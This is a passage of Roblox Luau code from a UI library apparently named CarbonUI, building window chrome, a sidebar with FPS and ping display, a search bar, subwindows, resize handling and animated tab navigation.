        Parent = sidebarFrame,
      }), "BackgroundColor3", "Raised")

      bindColor(makeUI("Frame", {
        Name = "SidebarDivider",
        Position = UDim2.new(1, -1, 0, 0),
        Size = UDim2.new(0, 1, 1, 0),
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = sidebarFrame,
      }), "BackgroundColor3", "Stroke")

      local brandCard = makeUI("Frame", {
        Name = "BrandCard",
        Position = UDim2.fromOffset(8, 8),
        Size = UDim2.new(1, -16, 0, 44),
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = sidebarFrame,
      })
      bindColor(brandCard, "BackgroundColor3", "Inset")
      roundCorners(brandCard, 10)
      addBorder(brandCard)
      makeDraggable(winFrame, brandCard)

      local sideLogo = logoTexture
        and makeUI("ImageLabel", {
          AnchorPoint = Vector2.new(0, 0.5),
          Position = UDim2.new(0, 7, 0.5, 0),
          Size = UDim2.fromOffset(26, 26),
          BackgroundTransparency = 1,
          Image = logoTexture,
          ZIndex = baseZ + 3,
          Parent = brandCard,
        })
        or createCarbonLogo(brandCard, 26)
      sideLogo.AnchorPoint = Vector2.new(0, 0.5)
      sideLogo.Position = UDim2.new(0, 7, 0.5, 0)
      sideLogo.ZIndex = baseZ + 3

      local sideTitle = makeUI("TextLabel", {
        Position = UDim2.fromOffset(39, 5),
        Size = UDim2.new(1, -44, 0, 16),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = opts.Name or CarbonTheme.Name,
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ZIndex = baseZ + 3,
        Parent = brandCard,
      })
      styleAccentText(sideTitle)

      local verPill = makeUI("Frame", {
        Position = UDim2.fromOffset(39, 23),
        Size = UDim2.fromOffset(36, 14),
        BackgroundColor3 = CarbonTheme.Accent2,
        BackgroundTransparency = 0.8,
        BorderSizePixel = 0,
        ZIndex = baseZ + 3,
        Parent = brandCard,
      })
      roundCorners(verPill, 5)
      bindColor(makeUI("UIStroke", {
        Thickness = 1,
        ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
        Parent = verPill,
      }), "Color", "Accent2")
      bindColor(makeUI("TextLabel", {
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = opts.Version or CarbonTheme.Version,
        TextColor3 = CarbonTheme.Accent2,
        TextSize = 9,
        TextXAlignment = Enum.TextXAlignment.Center,
        ZIndex = baseZ + 4,
        Parent = verPill,
      }), "TextColor3", "Accent2")

      local statusCard = makeUI("Frame", {
        Name = "SidebarStatusCard",
        Position = UDim2.new(0, 8, 1, -86),
        Size = UDim2.new(1, -16, 0, 42),
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = sidebarFrame,
      })
      bindColor(statusCard, "BackgroundColor3", "Inset")
      roundCorners(statusCard, 9)
      addBorder(statusCard)
      addPadding(statusCard, 7, 7, 6, 6)

      local avatarImg = makeUI("ImageLabel", {
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.new(0, 0, 0.5, 0),
        Size = UDim2.fromOffset(24, 24),
        BackgroundColor3 = CarbonTheme.Base,
        BorderSizePixel = 0,
        Image = localPlayer and ("rbxthumb://type=AvatarHeadShot&id=" .. tostring(localPlayer.UserId) .. "&w=100&h=100") or "",
        ZIndex = baseZ + 3,
        Parent = statusCard,
      })
      bindColor(avatarImg, "BackgroundColor3", "Base")
      roundCorners(avatarImg, 999)
      bindColor(makeUI("UIStroke", {
        Thickness = 1,
        ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
        Parent = avatarImg,
      }), "Color", "Accent2")

      bindColor(makeUI("TextLabel", {
        Position = UDim2.fromOffset(30, 1),
        Size = UDim2.new(1, -30, 0, 14),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = localPlayer and localPlayer.DisplayName or "Player",
        TextColor3 = CarbonTheme.Text,
        TextSize = 10,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ZIndex = baseZ + 3,
        Parent = statusCard,
      }), "TextColor3", "Text")

      local sideStatLbl = bindColor(makeUI("TextLabel", {
        Position = UDim2.fromOffset(30, 15),
        Size = UDim2.new(1, -30, 0, 12),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontMed,
        Text = "-- FPS  •  -- ms",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 9,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ZIndex = baseZ + 3,
        Parent = statusCard,
      }), "TextColor3", "SubText")

      local sideStatAcc, sideStatFrames = 0, 0
      trackConn(runSvc.Heartbeat:Connect(function(dt)
        if not (winFrame.Visible and sidebarFrame.Visible) then
          return
        end
        sideStatAcc += dt
        sideStatFrames += 1
        if sideStatAcc < 0.5 then
          return
        end
        local fps = math.floor(sideStatFrames / sideStatAcc + 0.5)
        sideStatAcc, sideStatFrames = 0, 0
        local pingTxt = "-- ms"
        protectedCall(function()
          local p = nil
          if localPlayer and localPlayer.GetNetworkPing then
            local np = localPlayer:GetNetworkPing()
            if type(np) == "number" and np == np and np > 0 then
              p = np * 1000
            end
          end
          if not p then
            local item = netStats.Network.ServerStatsItem["Data Ping"] or netStats.Network.ServerStatsItem["Data ping"]
            p = item and item:GetValue()
          end
          if p then
            pingTxt = tostring(math.floor(p + 0.5)) .. " ms"
          end
        end)
        sideStatLbl.Text = tostring(fps) .. " FPS  •  " .. pingTxt
      end))

      local utilityDock = makeUI("Frame", {
        Name = "UtilityDock",
        Position = UDim2.new(0, 8, 1, -38),
        Size = UDim2.new(1, -16, 0, 32),
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = sidebarFrame,
      })
      bindColor(utilityDock, "BackgroundColor3", "Inset")
      roundCorners(utilityDock, 9)
      addBorder(utilityDock)

      local sideLockBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.fromScale(0.5, 0.5),
        Size = UDim2.new(1, -12, 0, 24),
        Font = CarbonTheme.FontBold,
        Text = "Lock",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 10,
        BorderSizePixel = 0,
        ZIndex = baseZ + 3,
        Parent = utilityDock,
      })
      markSolidSurface(sideLockBtn)
      bindColor(sideLockBtn, "BackgroundColor3", "Base")
      roundCorners(sideLockBtn, 7)
      addBorder(sideLockBtn)
      trackConn(sideLockBtn.MouseButton1Click:Connect(function()
        CarbonUI:ToggleGuiLock()
      end))

      --// Top Content Toolbar (Active Tab Title, Inline Search, Collapse & Close)
      topBar = makeUI("Frame", {
        Position = UDim2.fromOffset(initSideW, 0),
        Size = UDim2.new(1, -initSideW, 0, headerH),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = winFrame,
      })
      addPadding(topBar, 12, 10, 0, 0)
      makeDraggable(winFrame, topBar)

      logoBadge = logoTexture
        and makeUI("ImageLabel", {
          AnchorPoint = Vector2.new(0, 0.5),
          Position = UDim2.new(0, 0, 0.5, 0),
          Size = UDim2.fromOffset(24, 24),
          BackgroundTransparency = 1,
          Image = logoTexture,
          Visible = false,
          ZIndex = baseZ + 2,
          Parent = topBar,
        })
        or createCarbonLogo(topBar, 24)
      logoBadge.AnchorPoint = Vector2.new(0, 0.5)
      logoBadge.Position = UDim2.new(0, 0, 0.5, 0)
      logoBadge.Visible = false

      local ctrlBtnW = userInput.TouchEnabled and 28 or 26
      local ctrlBtnH = userInput.TouchEnabled and 26 or 22
      local lockX = -(ctrlBtnW * 2 + 10)

      headerTitleLbl = makeUI("TextLabel", {
        Position = UDim2.fromOffset(32, 0),
        Size = UDim2.new(1, lockX - 64, 1, 0),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = opts.Name or CarbonTheme.Name,
        TextColor3 = CarbonTheme.Text,
        TextSize = 14,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        Visible = false,
        ZIndex = baseZ + 2,
        Parent = topBar,
      })
      styleAccentText(headerTitleLbl)

      activeTabTitleLbl = makeUI("TextLabel", {
        Position = UDim2.fromOffset(0, 0),
        Size = UDim2.new(0, 96, 1, 0),
        BackgroundTransparency = 1,
        Font = CarbonTheme.FontBold,
        Text = "",
        TextColor3 = CarbonTheme.Text,
        TextSize = 12,
        TextXAlignment = Enum.TextXAlignment.Left,
        TextTruncate = Enum.TextTruncate.AtEnd,
        ZIndex = baseZ + 2,
        Parent = topBar,
      })
      styleAccentText(activeTabTitleLbl)

      lockBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, lockX, 0.5, 0),
        Size = UDim2.fromOffset(50, ctrlBtnH),
        Font = CarbonTheme.FontBold,
        Text = "Lock",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 10,
        BorderSizePixel = 0,
        Visible = false,
        ZIndex = baseZ + 3,
        Parent = topBar,
      })
      markSolidSurface(lockBtn)
      bindColor(lockBtn, "BackgroundColor3", "Inset")
      roundCorners(lockBtn, 9)
      addBorder(lockBtn)
      trackConn(lockBtn.MouseButton1Click:Connect(function()
        CarbonUI:ToggleGuiLock()
      end))
      CarbonUI:OnGuiLock(function(locked)
        local labelTxt = locked and "Locked" or "Lock"
        local labelCol = locked and CarbonTheme.Accent or CarbonTheme.SubText
        lockBtn.Text = labelTxt
        lockBtn.TextColor3 = labelCol
        sideLockBtn.Text = labelTxt
        sideLockBtn.TextColor3 = labelCol
      end)

      collapseBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -(ctrlBtnW + 4), 0.5, 0),
        Size = UDim2.fromOffset(ctrlBtnW, ctrlBtnH),
        Font = CarbonTheme.FontBold,
        Text = "-",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 14,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = topBar,
      })
      markSolidSurface(collapseBtn)
      bindColor(collapseBtn, "BackgroundColor3", "Inset")
      bindColor(collapseBtn, "TextColor3", "SubText")
      roundCorners(collapseBtn, 9)
      addBorder(collapseBtn)

      closeBtn = makeUI("TextButton", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, 0, 0.5, 0),
        Size = UDim2.fromOffset(ctrlBtnW, ctrlBtnH),
        Font = CarbonTheme.FontBold,
        Text = "x",
        TextColor3 = CarbonTheme.SubText,
        TextSize = 13,
        AutoButtonColor = false,
        BorderSizePixel = 0,
        ZIndex = baseZ + 2,
        Parent = topBar,
      })
      markSolidSurface(closeBtn)
      bindColor(closeBtn, "BackgroundColor3", "Inset")
      bindColor(closeBtn, "TextColor3", "SubText")
      roundCorners(closeBtn, 9)
      addBorder(closeBtn)

      topDivider = bindColor(makeUI("Frame", {
        Position = UDim2.fromOffset(initSideW, headerH),
        Size = UDim2.new(1, -initSideW, 0, 1),
        BorderSizePixel = 0,
        ZIndex = baseZ + 1,
        Parent = winFrame,
      }), "BackgroundColor3", "Stroke")

      --// Tab Nav Holder (vertical inside sidebar in Side mode, horizontal pill bar in Top mode)
      tabBarWrap = makeUI("Frame", {
        Name = "CarbonTabBar",
        Position = UDim2.fromOffset(8, 60),
        Size = UDim2.new(0, initSideW - 16, 1, -152),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ClipsDescendants = true,
        ZIndex = baseZ + 2,
        Parent = winFrame,
      })
      bindColor(tabBarWrap, "BackgroundColor3", "Raised")
      roundCorners(tabBarWrap, 11)
      tabBarStroke = addBorder(tabBarWrap)
      tabBarStroke.Enabled = false

      tabNavScroll = makeUI("ScrollingFrame", {
        Name = "TabNav",
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ScrollBarThickness = 0,
        CanvasSize = UDim2.new(),
        AutomaticCanvasSize = Enum.AutomaticSize.Y,
        ScrollingDirection = Enum.ScrollingDirection.Y,
        ZIndex = baseZ + 4,
        Parent = tabBarWrap,
      })
      tabNavPad = addPadding(tabNavScroll, 2, 2, 2, 2)
      tabListLayout = makeUI("UIListLayout", {
        FillDirection = Enum.FillDirection.Vertical,
        HorizontalAlignment = Enum.HorizontalAlignment.Left,
        VerticalAlignment = Enum.VerticalAlignment.Top,
        Padding = UDim.new(0, 4),
        SortOrder = Enum.SortOrder.LayoutOrder,
        Parent = tabNavScroll,
      })

      --// Inline Search Bar (inside topBar in Side mode, full-width below tabs in Top mode)
      local searchH = userInput.TouchEnabled and 28 or 26
      searchWrapBar = makeUI("Frame", {
        Name = "CarbonSearchBar",
        Position = UDim2.fromOffset(initSideW + 112, math.floor((headerH - searchH) / 2)),
        Size = UDim2.new(1, -(initSideW + 112 + ctrlBtnW * 2 + 22), 0, searchH),
        BorderSizePixel = 0,
        ZIndex = baseZ + 3,
        Parent = winFrame,
      })
      bindColor(searchWrapBar, "BackgroundColor3", "Inset")
      roundCorners(searchWrapBar, 9)
      searchStroke = addBorder(searchWrapBar)

      searchBox = makeUI("TextBox", {
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        Font = CarbonTheme.Font,
        Text = "",
        PlaceholderText = "Search features...",
        PlaceholderColor3 = CarbonTheme.SubText,
        TextColor3 = CarbonTheme.Text,
        TextSize = 11,
        TextXAlignment = Enum.TextXAlignment.Left,
        ClearTextOnFocus = false,
        ZIndex = baseZ + 4,
        Parent = searchWrapBar,
      })
      bindColor(searchBox, "TextColor3", "Text")
      addPadding(searchBox, 9, 9, 0, 0)
      trackConn(searchBox.Focused:Connect(function()
        searchStroke.Color = CarbonTheme.Accent
      end))
      trackConn(searchBox.FocusLost:Connect(function()
        searchStroke.Color = CarbonTheme.Stroke
      end))

      contentBody = makeUI("Frame", {
        Position = UDim2.fromOffset(initSideW, headerH + 1),
        Size = UDim2.new(1, -initSideW, 1, -(headerH + 1)),
        BackgroundTransparency = 1,
        ZIndex = baseZ + 1,
        Parent = winFrame,
      })
      tabPagesContainer = contentBody
    end

    --// Close & Collapse behavior
    trackConn(closeBtn.MouseButton1Click:Connect(function()
      setVisible(winFrame, false)
      if winApi.onClose then
        winApi.onClose()
      end
      task.delay(0.2, function()
        if persistState then persistState() end
      end)
    end))

    local expandedSize = nil
    if collapseBtn then
      trackConn(collapseBtn.MouseButton1Click:Connect(function()
        if not isSubwindow then
          winApi:Toggle(false)
          return
        end
        collapsed = not collapsed
        if collapsed then
          expandedSize = winFrame.Size
          winFrame:SetAttribute("CarbonHubFullH", expandedSize.Y.Offset)
          animate(winFrame, 0.18, { Size = UDim2.new(expandedSize.X.Scale, expandedSize.X.Offset, 0, headerH + 1) })
          contentBody.Visible = false
          if sidebarFrame then sidebarFrame.Visible = false end
          if tabBarWrap then tabBarWrap.Visible = false end
          if searchWrapBar then searchWrapBar.Visible = false end
          if resizeHit then resizeHit.Visible = false end
          if applyTabLayout then applyTabLayout(tabLayoutMode) end
          collapseBtn.Text = "+"
        else
          winFrame:SetAttribute("CarbonHubFullH", nil)
          contentBody.Visible = true
          if tabBarWrap then tabBarWrap.Visible = true end
          if searchWrapBar then searchWrapBar.Visible = true end
          if resizeHit then resizeHit.Visible = true end
          animate(winFrame, 0.18, { Size = expandedSize or winSize })
          collapseBtn.Text = "-"
          if applyTabLayout then applyTabLayout(tabLayoutMode) end
          if placeNav then
            task.defer(function() placeNav(false) end)
          end
        end
      end))
    end

    --// Mobile backdrop for subwindows
    if isSubwindow then
      local subBackdrop = makeUI("TextButton", {
        Name = "WindowBackdrop",
        Size = UDim2.fromScale(1, 1),
        BackgroundColor3 = colorBlack,
        BackgroundTransparency = 0.45,
        BorderSizePixel = 0,
        AutoButtonColor = false,
        Text = "",
        Visible = false,
        Parent = uiRoot,
      })
      local function syncSubBackdrop()
        local show = getViewport().X < 700 and winFrame.Visible and winFrame.Parent ~= nil
        subBackdrop.Visible = show
        if show then
          carbonState._subModalZ += 2
          subBackdrop.ZIndex = carbonState._subModalZ
          winFrame.ZIndex = carbonState._subModalZ + 1
        end
      end
      trackConn(winFrame:GetPropertyChangedSignal("Visible"):Connect(syncSubBackdrop))
      trackConn(winFrame.AncestryChanged:Connect(syncSubBackdrop))
      trackConn(uiRoot:GetPropertyChangedSignal("AbsoluteSize"):Connect(syncSubBackdrop))
      trackConn(subBackdrop.MouseButton1Click:Connect(function()
        setVisible(winFrame, false)
        if winApi.onClose then
          winApi.onClose()
        end
      end))
      syncSubBackdrop()
    end

    --// Window resize / viewport clamping (does not fight drag)
    local baseSize = winFrame.Size
    local lastAppliedSize = nil
    local clamping = false
    local function clampWindowLayout()
      if clamping or not winFrame.Parent then
        return
      end
      if winFrame.Size ~= lastAppliedSize then
        baseSize = winFrame.Size
      end
      clamping = true
      local sc = math.max(uiScale.Scale, 0.01)
      local viewScaled = getViewport() / sc
      local minPadY = (userInput.TouchEnabled and not isSubwindow) and 12 or 8
      local maxW = math.max(1, viewScaled.X - 16)
      local minWinW = isSubwindow and 220 or (tabLayoutMode == "Side" and 300 or 260)
      local clampedW = math.clamp(baseSize.X.Offset, math.min(minWinW, maxW), maxW)

      local wm = carbonState.watermarkMetrics
      local targetX = nil
      if userInput.TouchEnabled and not isSubwindow and wm and wm.expanded then
        local curX = (winFrame.AbsolutePosition.X - uiRoot.AbsolutePosition.X) / sc
        if curX < wm.x + wm.width and curX + clampedW > wm.x then
          local rightX = wm.x + wm.width + 8
          local leftX = wm.x - clampedW - 8
          if rightX + clampedW <= viewScaled.X - 8 then
            targetX = rightX
          elseif leftX >= 8 then
            targetX = leftX
          else
            minPadY = math.max(minPadY, wm.y + wm.height + 8)
          end
        end
      end

      local maxH = math.max(headerH + 1, viewScaled.Y - minPadY - 8)
      local clampedH = math.min(baseSize.Y.Offset, maxH)
      if not winFrame:GetAttribute("CarbonHubFullH") and baseSize.Y.Offset > headerH + 1 then
        clampedH = math.max(clampedH, math.min(isSubwindow and 180 or 220, maxH))
      end

      lastAppliedSize = UDim2.fromOffset(clampedW, clampedH)
      winFrame.Size = lastAppliedSize
      if not isSubwindow then
        if applyTabLayout then
          applyTabLayout(tabLayoutMode, clampedW)
        end
      end
      local curRel = (winFrame.AbsolutePosition - uiRoot.AbsolutePosition) / sc
      targetX = targetX or math.clamp(curRel.X, 8, math.max(8, viewScaled.X - clampedW - 8))
      local targetY = math.clamp(curRel.Y, minPadY, math.max(minPadY, viewScaled.Y - clampedH - 8))
      if targetX ~= curRel.X or targetY ~= curRel.Y then
        local p = winFrame.Position
        winFrame.Position = UDim2.new(p.X.Scale, p.X.Offset + targetX - curRel.X, p.Y.Scale, p.Y.Offset + targetY - curRel.Y)
      end
      clamping = false
    end

    if not isSubwindow then
      carbonState._mainClamp = clampWindowLayout
    end
    trackConn(winFrame:GetPropertyChangedSignal("Size"):Connect(function() task.defer(clampWindowLayout) end))
    trackConn(uiRoot:GetPropertyChangedSignal("AbsoluteSize"):Connect(clampWindowLayout))
    task.defer(clampWindowLayout)

    --// Bottom-right resize handle (concentric diagonal pill grip)
    resizeHit = makeUI("TextButton", {
      AnchorPoint = Vector2.new(1, 1),
      Position = UDim2.new(1, -4, 1, -4),
      Size = UDim2.fromOffset(16, 16),
      BackgroundTransparency = 1,
      Text = "",
      ZIndex = baseZ + 8,
      Parent = winFrame,
    })
    local gripA = makeUI("Frame", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = UDim2.fromOffset(8, 8),
      Size = UDim2.fromOffset(10, 2),
      Rotation = -45,
      BorderSizePixel = 0,
      ZIndex = baseZ + 8,
      Parent = resizeHit,
    })
    roundCorners(gripA, 999)
    bindColor(gripA, "BackgroundColor3", "SubText")
    local gripB = makeUI("Frame", {
      AnchorPoint = Vector2.new(0.5, 0.5),
      Position = UDim2.fromOffset(11, 11),
      Size = UDim2.fromOffset(5, 2),
      Rotation = -45,
      BorderSizePixel = 0,
      ZIndex = baseZ + 8,
      Parent = resizeHit,
    })
    roundCorners(gripB, 999)
    bindColor(gripB, "BackgroundColor3", "SubText")
    trackConn(resizeHit.MouseEnter:Connect(function()
      animate(gripA, 0.1, { BackgroundColor3 = CarbonTheme.Accent })
      animate(gripB, 0.1, { BackgroundColor3 = CarbonTheme.Accent })
    end))
    trackConn(resizeHit.MouseLeave:Connect(function()
      animate(gripA, 0.1, { BackgroundColor3 = CarbonTheme.SubText })
      animate(gripB, 0.1, { BackgroundColor3 = CarbonTheme.SubText })
    end))

    local resizeInput, resizeStartPos, resizeStartSize, resizeWinPos
    trackConn(resizeHit.InputBegan:Connect(function(input)
      if not resizeInput and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
        resizeInput = input
        resizeStartPos = input.Position
        resizeStartSize = winFrame.AbsoluteSize
        resizeWinPos = winFrame.Position
      end
    end))
    trackConn(userInput.InputEnded:Connect(function(input)
      if input == resizeInput then
        resizeInput = nil
        if persistState then persistState() end
      end
    end))
    trackConn(userInput.InputChanged:Connect(function(input)
      if not resizeInput then
        return
      end
      if input == resizeInput or (resizeInput.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseMovement) then
        local sc = math.max(uiScale.Scale, 0.01)
        local delta = input.Position - resizeStartPos
        local curW, curH = resizeStartSize.X / sc, resizeStartSize.Y / sc
        local maxW = math.max(1, getViewport().X / sc - 16)
        local maxH = math.max(1, getViewport().Y / sc - 16)
        local newW = math.clamp(curW + delta.X / sc, math.min(isSubwindow and 220 or (tabLayoutMode == "Side" and 300 or 260), maxW), maxW)
        local newH = math.clamp(curH + delta.Y / sc, math.min(isSubwindow and 180 or 220, maxH), maxH)
        winFrame.Size = UDim2.fromOffset(math.floor(newW), math.floor(newH))
        winFrame.Position = UDim2.new(
          resizeWinPos.X.Scale,
          math.floor(resizeWinPos.X.Offset + (newW - curW) * 0.5),
          resizeWinPos.Y.Scale,
          math.floor(resizeWinPos.Y.Offset + (newH - curH) * 0.5)
        )
        winSize = winFrame.Size
      end
    end))

    --// Scrollable Page + Auto-Sizing Section Card Builders
    local function createTabScroll(parent)
      local scr = makeUI("ScrollingFrame", {
        Size = UDim2.fromScale(1, 1),
        BackgroundTransparency = 1,
        BorderSizePixel = 0,
        ScrollBarThickness = 3,
        CanvasSize = UDim2.new(),
        AutomaticCanvasSize = Enum.AutomaticSize.Y,
        ScrollingDirection = Enum.ScrollingDirection.Y,
        Parent = parent,
      })
      bindColor(scr, "ScrollBarImageColor3", "Accent2")
      addPadding(scr, CarbonTheme.Pad, CarbonTheme.Pad, 6, 18)
      makeUI("UIListLayout", {
        Padding = UDim.new(0, 8),
        SortOrder = Enum.SortOrder.LayoutOrder,
        Parent = scr,
      })
      return scr
    end

    local function createSectionCard(parentScroll, titleText)
      local sec = makeUI("Frame", {
        Name = "CarbonSection",
        Size = UDim2.new(1, 0, 0, 0),
        AutomaticSize = Enum.AutomaticSize.Y,
        BorderSizePixel = 0,
        Parent = parentScroll,
      })
      bindColor(sec, "BackgroundColor3", "Raised")
      roundCorners(sec, 12)
      addBorder(sec)

      makeUI("UIListLayout", {
        Padding = UDim.new(0, 6),
        SortOrder = Enum.SortOrder.LayoutOrder,
        Parent = sec,
      })
      addPadding(sec, 9, 9, 9, 9)

      if titleText then
        local hdr = makeUI("Frame", {
          Name = "SectionHeader",
          Size = UDim2.new(1, 0, 0, 22),
          BackgroundTransparency = 1,
          LayoutOrder = 0,
          Parent = sec,
        })
        local divLine = bindColor(makeUI("Frame", {
          AnchorPoint = Vector2.new(0, 0.5),
          Position = UDim2.new(0, 0, 0.5, 0),
          Size = UDim2.new(1, 0, 0, 1),
          BorderSizePixel = 0,
          Parent = hdr,
        }), "BackgroundColor3", "Stroke")
        makeUI("UIGradient", {
          Transparency = NumberSequence.new({
            NumberSequenceKeypoint.new(0, 0),
            NumberSequenceKeypoint.new(0.7, 0.35),
            NumberSequenceKeypoint.new(1, 1),
          }),
          Parent = divLine,
        })

        local pill = makeUI("Frame", {
          AnchorPoint = Vector2.new(0, 0.5),
          Position = UDim2.new(0, 4, 0.5, 0),
          Size = UDim2.fromOffset(0, 20),
          AutomaticSize = Enum.AutomaticSize.X,
          BorderSizePixel = 0,
          ZIndex = 2,
          Parent = hdr,
        })
        bindColor(pill, "BackgroundColor3", "Base")
        roundCorners(pill, 6)
        addBorder(pill)
        addPadding(pill, 8, 8, 0, 0)

        styleAccentText(makeUI("TextLabel", {
          Size = UDim2.fromOffset(0, 20),
          AutomaticSize = Enum.AutomaticSize.X,
          BackgroundTransparency = 1,
          Font = CarbonTheme.FontBold,
          Text = string.upper(titleText),
          TextColor3 = CarbonTheme.Text,
          TextSize = 10,
          TextXAlignment = Enum.TextXAlignment.Center,
          ZIndex = 3,
          Parent = pill,
        }))
      end

      return sec
    end

    --// Subwindow Toggle Attachment Helper
    local function createWindowToggleControl(parent, wOpts)
      wOpts = wOpts or {}
      local toggleCtrl = createRawToggle(parent, wOpts)
      local subWin = nil
      local subTitle = wOpts.Text or "Window"
      local subKey = wOpts.Key or subTitle

      local function ensureSubWindow()
        if subWin then
          return subWin
        end
        subWin = createWindowInternal({ Name = subTitle, Position = wOpts.Position }, true)
        subWin.Instance.Visible = wOpts.Default and true or false
        subWin.onClose = function()
          toggleCtrl.Set(false, false)
        end
        toggleCtrl.ShowHint()
        toggleCtrl.SetSettings(function()
          carbonState._subModalZ += 2
          subWin.Instance.ZIndex = carbonState._subModalZ
          subWin.Instance.Visible = true
        end)
        local saved = carbonState.savedWindows[subKey]
        if saved then
          if saved.pos then
            subWin.Instance.Position = UDim2.new(saved.pos[1], saved.pos[2], saved.pos[3], saved.pos[4])
          end
          if saved.size and saved.size[1] and saved.size[1] > 0 then
            subWin.Instance.Size = UDim2.new(0, saved.size[1], 0, saved.size[2])
          end
        end
        return subWin
      end

      carbonState.windowControls[subKey] = {
        getFrame = function() return subWin and subWin.Instance end,
        getVisible = function() return toggleCtrl.Get() end,
        setVisible = function(vis) toggleCtrl.Set(vis, true) end,
      }

      toggleCtrl.OnChange(function(vis)
        local w = ensureSubWindow()
        if vis then
          carbonState._subModalZ += 2
          w.Instance.ZIndex = carbonState._subModalZ
        end
        setVisible(w.Instance, vis)
      end)
      toggleCtrl.SetSettings(function()
        local w = ensureSubWindow()
        carbonState._subModalZ += 2
        w.Instance.ZIndex = carbonState._subModalZ
        w.Instance.Visible = true
      end)

      local saved = carbonState.savedWindows[subKey]
      if saved and saved.visible then
        toggleCtrl.Set(true, true)
      end

      local api = { Instance = toggleCtrl.Frame }
      local methods = {
        "AddToggle", "AddSlider", "AddDropdown", "AddFontDropdown",
        "AddKeybind", "AddButton", "AddLabel", "AddSection",
        "AddWindowToggle", "AddTextbox",
      }
      for _, m in ipairs(methods) do
        api[m] = function(_, arg)
          local w = ensureSubWindow()
          return w[m](w, arg)
        end
      end
      function api:Set(val, fireCb) toggleCtrl.Set(val, fireCb) end
      function api:Get() return toggleCtrl.Get() end
      function api:OnChange(fn) toggleCtrl.OnChange(fn) end
      function api:Window() return ensureSubWindow() end

      if wOpts.Default then
        ensureSubWindow().Instance.Visible = true
      end
      return api
    end

    --// Subwindow API return
    if isSubwindow then
      local subScroll = createTabScroll(contentBody)
      local activeSec = nil
      local function getSec()
        if not activeSec then
          activeSec = createSectionCard(subScroll, nil)
        end
        return activeSec
      end
      controlMixin.attach(winApi, getSec)
      function winApi:AddSection(title)
        activeSec = createSectionCard(subScroll, title)
        return { Instance = activeSec }
      end
      function winApi:AddWindowToggle(wOpts)
        return createWindowToggleControl(getSec(), wOpts)
      end
      function winApi:Close()
        winFrame:Destroy()
      end
      return winApi
    end

    --// Main Window Smooth Tab Pills + Live Search + Top/Side Layout Switcher
    local activeTabScroll = nil

    --// UI Smooth Navigation (Liquid Tab Indicator + Elastic Glide + Auto-Scroll)
    local TW_LEAD = TweenInfo.new(0.24, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)
    local TW_TRAIL = TweenInfo.new(0.40, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

    local function createLiquid(holder, apply)
      local L = { tw = {}, placed = false }
      L.a = Instance.new("NumberValue")
      L.b = Instance.new("NumberValue")
      L.a.Name = "LiquidA"
      L.b.Name = "LiquidB"
      L.a.Parent, L.b.Parent = holder, holder
      local function paint()
        apply(L.a.Value, L.b.Value)
      end
      trackConn(L.a.Changed:Connect(paint))
      trackConn(L.b.Changed:Connect(paint))
      function L.to(a, b, animate)
        for _, t in ipairs(L.tw) do
          t:Cancel()
        end
        table.clear(L.tw)
        if not animate or not L.placed then
          L.placed = true
          L.a.Value, L.b.Value = a, b
          paint()
          return
        end
        local forward = a > L.a.Value
        local twA = tweenSvc:Create(L.a, forward and TW_TRAIL or TW_LEAD, { Value = a })
        local twB = tweenSvc:Create(L.b, forward and TW_LEAD or TW_TRAIL, { Value = b })
        table.insert(L.tw, twA)
        table.insert(L.tw, twB)
        twA:Play()
        twB:Play()
      end
      return L
    end

    local navPill, navAccent, navLiquid, placeNav
    local currentNavFixedPos, currentNavFixedSize
    local activeTabBtn = nil

    if tabBarWrap then
      if tabNavScroll then
        tabNavScroll.ZIndex = baseZ + 5
      end
      navPill = makeUI("Frame", {
        Name = "CarbonNavLiquidPill",
        BackgroundColor3 = CarbonTheme.Sel,
        BorderSizePixel = 0,
        Visible = false,
        Active = false,
        ZIndex = baseZ + 1,
        Parent = tabBarWrap,
      })
      bindColor(navPill, "BackgroundColor3", "Sel")
      roundCorners(navPill, 8)

      navAccent = makeUI("Frame", {
        Name = "CarbonNavLiquidAccent",
